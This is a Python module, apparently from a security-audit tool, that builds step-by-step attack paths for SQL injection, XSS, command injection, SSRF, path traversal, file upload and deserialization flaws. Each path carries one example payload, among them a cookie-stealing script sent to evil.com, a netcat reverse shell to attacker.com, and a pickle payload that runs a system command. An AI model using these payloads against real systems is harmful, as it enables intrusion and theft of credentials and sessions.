"""攻击路径规划器  规划从入口到漏洞利用的完整攻击链"""
from ..core.models import AttackPath, AttackStep, SuspiciousPoint

class AttackPlanner:
    """攻击路径规划器。根据可疑点规划攻击者的利用路径"""

    def plan(self, sp: SuspiciousPoint) -> AttackPath:
        vuln = sp.vulnerability_type
        handlers = {
            "SQL Injection": self._plan_sqli,
            "Cross-Site Scripting (XSS)": self._plan_xss,
            "Remote Code Execution": self._plan_rce,
            "SSRF": self._plan_ssrf,
            "Path Traversal": self._plan_path_traversal,
            "File Upload": self._plan_file_upload,
            "Insecure Deserialization": self._plan_deserialization,
        }
        if vuln in handlers:
            return handlers[vuln](sp)
        return AttackPath(
            vulnerability_type=vuln,
            steps=[
                AttackStep(step_no=1, description=f"目标代码存在 {vuln} 漏洞",
                          code_reference=f"{sp.file_path}:{sp.line_no}"),
                AttackStep(step_no=2, description="攻击者可利用此漏洞进行进一步攻击"),
            ],
        )

    def _plan_sqli(self, sp: SuspiciousPoint) -> AttackPath:
        return AttackPath(vulnerability_type="SQL Injection", steps=[
            AttackStep(1, "识别注入点", f"{sp.file_path}:{sp.line_no}"),
            AttackStep(2, "测试注入语法"),
            AttackStep(3, "确定注入类型: 数字型/字符型"),
            AttackStep(4, "利用UNION查询获取数据"),
            AttackStep(5, "提取数据库结构"),
            AttackStep(6, "进一步利用: 读写文件/命令执行"),
        ], payload_example="' UNION SELECT username,password FROM users--")

    def _plan_xss(self, sp: SuspiciousPoint) -> AttackPath:
        return AttackPath(vulnerability_type="Cross-Site Scripting (XSS)", steps=[
            AttackStep(1, "识别输出点", f"{sp.file_path}:{sp.line_no}"),
            AttackStep(2, "测试XSS payload"),
            AttackStep(3, "绕过过滤/WAF"),
            AttackStep(4, "窃取Cookie/会话劫持"),
        ], payload_example='<script>fetch("http://evil.com?c="+document.cookie)</script>')

    def _plan_rce(self, sp: SuspiciousPoint) -> AttackPath:
        return AttackPath(vulnerability_type="Remote Code Execution", steps=[
            AttackStep(1, "识别命令注入点", f"{sp.file_path}:{sp.line_no}"),
            AttackStep(2, "测试命令分隔符"),
            AttackStep(3, "建立反向Shell"),
            AttackStep(4, "内网渗透"),
        ], payload_example="; nc -e /bin/bash attacker.com 4444")

    def _plan_ssrf(self, sp: SuspiciousPoint) -> AttackPath:
        return AttackPath(vulnerability_type="SSRF", steps=[
            AttackStep(1, "识别请求伪造点", f"{sp.file_path}:{sp.line_no}"),
            AttackStep(2, "探测内网存活主机"),
            AttackStep(3, "访问云元数据"),
            AttackStep(4, "攻击内网服务"),
        ], payload_example="http://169.254.169.254/latest/meta-data/")

    def _plan_path_traversal(self, sp: SuspiciousPoint) -> AttackPath:
        return AttackPath(vulnerability_type="Path Traversal", steps=[
            AttackStep(1, "识别路径控制点", f"{sp.file_path}:{sp.line_no}"),
            AttackStep(2, "测试../路径穿越"),
            AttackStep(3, "读取敏感文件"),
        ], payload_example="../../../etc/passwd")

    def _plan_file_upload(self, sp: SuspiciousPoint) -> AttackPath:
        return AttackPath(vulnerability_type="File Upload", steps=[
            AttackStep(1, "识别上传点", f"{sp.file_path}:{sp.line_no}"),
            AttackStep(2, "绕过类型检查"),
            AttackStep(3, "上传WebShell"),
        ], payload_example="shell.php")

    def _plan_deserialization(self, sp: SuspiciousPoint) -> AttackPath:
        return AttackPath(vulnerability_type="Insecure Deserialization", steps=[
            AttackStep(1, "识别反序列化点", f"{sp.file_path}:{sp.line_no}"),
            AttackStep(2, "构造Gadget Chain"),
            AttackStep(3, "触发RCE"),
        ], payload_example="cos\\nsystem\\n(S'id'\\ntR.")
